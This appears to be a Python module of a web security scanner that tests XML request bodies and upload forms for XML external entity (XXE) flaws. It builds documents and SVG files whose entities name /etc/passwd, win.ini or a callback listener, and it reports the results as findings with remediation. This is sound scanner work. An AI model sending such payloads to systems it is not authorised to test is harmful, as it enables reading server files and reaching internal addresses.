"""An external entity in an XML document: does the server's parser fetch it?

An XML parser that resolves external entities reads whatever a document's
declaration names — a file of the server, an address only the server can
reach — and puts it where the document refers to the entity. Whoever writes
the document then reads the server's files through it.

Two questions are asked of a body that is XML, both with both keys (a
request with a body changes something, or may):

``xml.entity_file``
    The document with one entity that names a proof file — ``/etc/passwd``,
    then ``win.ini``: the two files every user of their system may read —
    and a reference to it where the document had its first text. The file's
    own first lines in the answer, and not in the answer to the document as
    it was, are the proof.

``xml.entity_callback``
    The document with one entity that names an address of the callback
    listener (app/oast). A request arriving there is the proof: nothing has
    to be written back for it. Needs a listener the target can reach.

Which bodies: a function whose specification states an XML body (its fields
are not in the catalog, so a document of one element is sent), and a request
a page's script was seen to send with an XML body (the document as it was
seen, with its first text replaced).

The same two entities go into files for the upload class
(:func:`upload_files`, sent by app/scanning/attacks.py): an SVG image and a
small XML document, each with the listener's entity, where an upload form
takes such a file.

The declarations are fixed values of the engine
(app/scanning/attack_values.py, ``xml.entity``): one external entity, one of
three things it may name, no parameter entity and no entity inside another.
The document a target sent is never parsed here: it is read with patterns,
so that nothing of it is resolved by this engine either.
"""

from __future__ import annotations

import re
from typing import TYPE_CHECKING

from app.enums import Confidence, Severity, TestClass
from app.scanning import attack_values, exchanges, oracles, places
from app.scanning.normalize import RawFinding
from app.scanning.tactics import STATE_CHANGING, Outcome, Run, tactic

if TYPE_CHECKING:
    from app.oast.session import Planted
    from app.oast.store import Hit
    from app.scanning.places import Place

# Whose callbacks these are, among those of one run (app/oast/session.py).
OWNER = "xml.entity"
UPLOAD_OWNER = "xml.upload"

_CVSS_READS = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N"
_CVSS_FETCHES = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N"
REMEDIATION = (
    "Switch off document type declarations and external entities in the XML parser — most "
    "libraries have one setting for each (disallow-doctype-decl, "
    "external-general-entities, resolve_entities=False) — or use a parser that refuses "
    "them by default. Where the format does not need a DOCTYPE, refuse a document that "
    "holds one."
)

_PROLOG = re.compile(r"^\s*<\?xml[^>]*\?>", re.I)
_DOCTYPE = re.compile(r"<!DOCTYPE[^>\[]*(?:\[[^\]]*\])?[^>]*>", re.I)
_COMMENT = re.compile(r"<!--.*?-->", re.S)
_ROOT = re.compile(r"<([A-Za-z_][\w.\-]*(?::[A-Za-z_][\w.\-]*)?)(?=[\s/>])")
# The first text an element holds: between a start tag and the next tag.
_FIRST_TEXT = re.compile(r"(<[A-Za-z_][^<>]*[^/<>]>|<[A-Za-z_]>)([^<>&]*[^<>&\s][^<>&]*)(?=<)")
MAX_DOCUMENT = 20_000
# What is sent where nothing is known of the document a function takes.
_BARE_ROOT = "rs"
_BARE = f'<?xml version="1.0"?>{{declaration}}<{_BARE_ROOT}>{{held}}</{_BARE_ROOT}>'


def is_xml(place: Place) -> bool:
    return place.kind == places.BODY and places.is_xml(place.name)


def plain_document(sample: str) -> str:
    """The document as it is sent with nothing under test."""
    if sample.strip() and len(sample) <= MAX_DOCUMENT and _ROOT.search(_stripped(sample)):
        return sample
    return _BARE.format(declaration="", held="rs")


def _stripped(text: str) -> str:
    """A document without its prolog, its comments and its own DOCTYPE."""
    return _DOCTYPE.sub("", _COMMENT.sub("", _PROLOG.sub("", text, count=1)), count=1)


def document(sample: str, declaration: str) -> str:
    """``sample`` with ``declaration`` — a fixed value with ``{root}`` — in
    front of its root element and a reference to the entity where its first
    text stood. A sample that is empty, too long, or no document is not
    used: a document of one element is sent in its place."""
    if lint := attack_values.lint_fixed(attack_values.XML_ENTITY, declaration):
        raise ValueError("; ".join(lint))  # not one of the engine's own: not sent
    body = _stripped(sample) if sample.strip() and len(sample) <= MAX_DOCUMENT else ""
    root = _ROOT.search(body)
    if root is None:
        return _BARE.format(
            declaration=declaration.replace("{root}", _BARE_ROOT),
            held=attack_values.XML_ENTITY_REFERENCE,
        )
    body = body[root.start() :]
    declared = declaration.replace("{root}", root.group(1))
    referred, count = _FIRST_TEXT.subn(
        lambda m: m.group(1) + attack_values.XML_ENTITY_REFERENCE, body, count=1
    )
    if not count:
        # No text anywhere: the reference goes in front of the root's end.
        end = body.rfind("</")
        if end == -1:
            return _BARE.format(
                declaration=declaration.replace("{root}", _BARE_ROOT),
                held=attack_values.XML_ENTITY_REFERENCE,
            )
        referred = body[:end] + attack_values.XML_ENTITY_REFERENCE + body[end:]
    return f'<?xml version="1.0"?>{declared}{referred}'


def sample_root(sample: str) -> str:
    """The name of a document's root element ("rs" where it has none)."""
    found = _ROOT.search(_stripped(sample)) if sample.strip() else None
    return found.group(1) if found else _BARE_ROOT


def _said(place: Place) -> str:
    return f"{place.method} {place.path}"


@tactic(
    "xml.entity_file",
    TestClass.INJECTION_PROBES,
    "CWE-611",
    "an XML body is sent with one external entity that names /etc/passwd, then win.ini — "
    "two files every user of their system may read — and a reference to it where the "
    "document had its first text; the file's first lines in the answer are the proof. "
    "Each request does what the function does",
    kinds={places.BODY},
    tier=STATE_CHANGING,
    requests=3,
    wants=is_xml,
)
def entity_file(run: Run, place: Place) -> Outcome:
    out = Outcome()
    usual = plain_document(place.sample)
    for declaration, (_address, name) in zip(
        attack_values.XML_ENTITY_FILES, attack_values.XML_PROOF_FILES, strict=True
    ):
        sent = document(place.sample, declaration)
        answer = place.send(run.client, sent)
        if answer is None:
            continue
        asked = oracles.Asked(
            place=place,
            written=sent,
            tokens=oracles.Tokens(),
            answer=answer,
            send=lambda value: place.send(run.client, value),
            plain=lambda: place.send(run.client, usual),
        )
        shown = oracles.BY_KEY["file_signature"].check(asked)
        if not shown.holds:
            continue
        out.findings.append(
            RawFinding(
                title=f"XML body of {_said(place)} resolves an external entity (XXE)",
                description=(
                    f"{_said(place)} takes an XML document, and its parser resolves external "
                    f"entities: a document whose declaration names {name} was answered with "
                    "that file's own first lines where the document referred to the entity. "
                    "Whoever writes the document chooses which file of the server is read — "
                    "its configuration and its credentials first — and can make the server "
                    "fetch addresses only it can reach. Only this one file, which every user "
                    "of the system may read, was named. The request does what the function "
                    "does, once for each time it was sent."
                ),
                severity=Severity.HIGH,
                confidence=Confidence.HIGH,
                cwe="CWE-611",
                owasp_category="A05:2021",
                cvss_vector=_CVSS_READS,
                endpoint=place.path,
                param="XML body",
                evidence=(
                    f"{_said(place)} with <!DOCTYPE …[<!ENTITY {attack_values.XML_ENTITY_NAME} "
                    f"SYSTEM …{name}>]> and {attack_values.XML_ENTITY_REFERENCE} in the "
                    f"document -> HTTP {answer.status}; {shown.said}."
                ),
                remediation=REMEDIATION,
                proof=list(shown.proof),
                check="injection_probes.xml_external_entity_file",
            )
        )
        break
    return out


@tactic(
    "xml.entity_callback",
    TestClass.INJECTION_PROBES,
    "CWE-611",
    "an XML body is sent once with one external entity that names an address of the "
    "callback listener; a request arriving there is the proof. Needs a listener the "
    "target can reach. The request does what the function does",
    kinds={places.BODY},
    tier=STATE_CHANGING,
    requests=1,
    wants=is_xml,
)
def entity_callback(run: Run, place: Place) -> Outcome:
    out = Outcome()
    oob = run.ctx.oob
    if oob is None or not oob.listening():
        if "xml-entity-no-listener" not in run.ctx.once:
            run.ctx.once.add("xml-entity-no-listener")
            run.ctx.limits.append(
                "an XML body was not sent an entity that names the callback listener: "
                + (
                    "no callback address is configured (RS_OAST_PUBLIC_URL)"
                    if oob is None
                    else "the callback listener is not running (python -m app.oast)"
                )
            )
        return out
    planted = oob.plant(
        place.path,
        "XML body",
        f"{_said(place)} with an XML document whose external entity names {{url}}",
        owner=OWNER,
    )
    sent = document(place.sample, attack_values.XML_ENTITY_CALLBACK).replace(
        attack_values.XML_CALLBACK, planted.url
    )
    answer = place.send(run.client, sent)
    if answer is not None:
        run.ctx.target_ips.update(answer.resolved_ips or ())
        run.answers[(OWNER, (planted.token, "", "", ""))] = answer
    return out


_NOT_THE_TARGETS = (
    "The request came from an address that is not the target's — an outbound proxy, as a "
    "rule, or something else that reads what the target is sent and opens the addresses in "
    "it. That makes this a lead: a person must confirm that it is the target's own parser "
    "that fetched it. "
)


def _fetched(
    planted: Planted,
    hits: list[Hit],
    target_ips: set[str],
    what: str,
    proof: list,
    check: str = "injection_probes.xml_external_entity_fetched",
) -> RawFinding:
    """``check``: the registered check it is filed as: the probe of an XML
    body's, or an uploaded file's (app/scanning/check_registry.yaml)."""
    first = hits[0]
    waited = max(0.0, (first.received_at - planted.at).total_seconds())
    from_target = first.remote_addr in target_ips
    return RawFinding(
        title=f"{what} makes the server fetch an external entity (XXE)",
        description=(
            f"{planted.sent.split(' with ', 1)[0]} was sent an XML document whose "
            "declaration names an address of RiftScope's callback listener as an external "
            "entity, and a request for it arrived there: the server's XML parser resolves "
            "external entities. Pointed at a file of the server or at an address only the "
            "server can reach, the same parser reads it. "
            + (
                "The request came from the target's own address. "
                if from_target
                else _NOT_THE_TARGETS
            )
            + "Nothing was read: the entity named the listener and nothing else."
        ),
        severity=Severity.HIGH,
        confidence=Confidence.HIGH if from_target else Confidence.MEDIUM,
        cwe="CWE-611",
        owasp_category="A05:2021",
        cvss_vector=_CVSS_FETCHES,
        endpoint=planted.endpoint,
        param=planted.param,
        evidence=(
            f"Sent {planted.sent}. {waited:.1f} s later the callback listener received "
            f"{first.method} {first.path} from {first.remote_addr or 'an unknown address'}"
            + (f" (User-Agent: {first.user_agent})" if first.user_agent else "")
            + (f"; {len(hits)} request(s) in all." if len(hits) > 1 else ".")
        ),
        remediation=REMEDIATION,
        proof=proof,
        check=check,
    )


def settle(run: Run) -> list[RawFinding]:
    """After the last XML body of a run: its callbacks are given their time,
    and each that came is a finding."""
    oob = run.ctx.oob
    if oob is None or not any(p.owner == OWNER for p in oob.planted.values()):
        return []
    if oob.unanswered_of(OWNER):
        oob.wait()
    found: list[RawFinding] = []
    for planted, hits in oob.heard(OWNER):
        answer = run.answers.get((OWNER, (planted.token, "", "", "")))
        proof = (
            exchanges.proof(answer, "the request that carried the entity")
            if answer is not None
            else []
        )
        where = planted.sent.split(" with ", 1)[0]  # "POST /api/import"
        found.append(_fetched(planted, hits, run.ctx.target_ips, f"XML body of {where}", proof))
    return found


# ── files for the upload class ───────────────────────────────────────────────

SVG = "svg"
XML = "xml"
UPLOAD_FILES: tuple[tuple[str, str, str], ...] = (
    # (kind, suffix, media type)
    (SVG, ".svg", "image/svg+xml"),
    (XML, ".xml", "application/xml"),
)


def upload_file(kind: str, callback: str, tag: str) -> str:
    """The text of one file for the upload class: an SVG image or a small
    XML document whose one external entity names ``callback`` — an address
    of the listener — and that holds ``tag``, the run's mark for its files."""
    if not re.fullmatch(r"[A-Za-z0-9-]{1,80}", tag):
        raise ValueError("a file's mark is letters, digits and hyphens")
    root = "svg" if kind == SVG else _BARE_ROOT
    declaration = attack_values.XML_ENTITY_CALLBACK
    if lint := attack_values.lint_fixed(attack_values.XML_ENTITY, declaration):
        raise ValueError("; ".join(lint))
    declared = declaration.replace("{root}", root).replace(attack_values.XML_CALLBACK, callback)
    held = f"{attack_values.XML_ENTITY_REFERENCE} {tag}"
    if kind == SVG:
        return (
            f'<?xml version="1.0" standalone="no"?>{declared}'
            '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1">'
            f"<text>{held}</text></svg>"
        )
    return f'<?xml version="1.0"?>{declared}<{root}>{held}</{root}>'


def accepts(accept: str) -> list[str]:
    """Which of the two files an upload field takes, by what its page says
    it accepts ("" = it does not say: both)."""
    said = accept.strip().lower()
    if not said or "*/*" in said:
        return [SVG, XML]
    takes: list[str] = []
    if "svg" in said or "image/*" in said:
        takes.append(SVG)
    if re.search(r"(?:^|[\s,./+])xml(?:$|[\s,;])", said) and (
        "text/xml" in said or "application/xml" in said or ".xml" in said
    ):
        takes.append(XML)
    return takes


def uploaded_finding(
    planted: Planted, hits: list[Hit], target_ips: set[str], kind: str
) -> RawFinding:
    what = "Uploaded SVG file" if kind == SVG else "Uploaded XML file"
    finding = _fetched(
        planted, hits, target_ips, what, [], check="file_upload_abuse.xml_external_entity"
    )
    finding.description = (
        f"The upload form at {planted.endpoint} took "
        + ("an SVG image" if kind == SVG else "an XML document")
        + " whose declaration names an address of RiftScope's callback listener as an "
        "external entity, and a request for it arrived there: something on the server's "
        "side opens uploaded files with an XML parser that resolves external entities — a "
        "thumbnailer, a converter, a virus scanner, an importer. Whoever uploads a file "
        "then chooses a file of the server, or an address only the server can reach, for "
        "that parser to read. "
        + ("" if finding.confidence == Confidence.HIGH else _NOT_THE_TARGETS)
        + "The file named the listener and nothing else; it is still on the server."
    )
    return finding
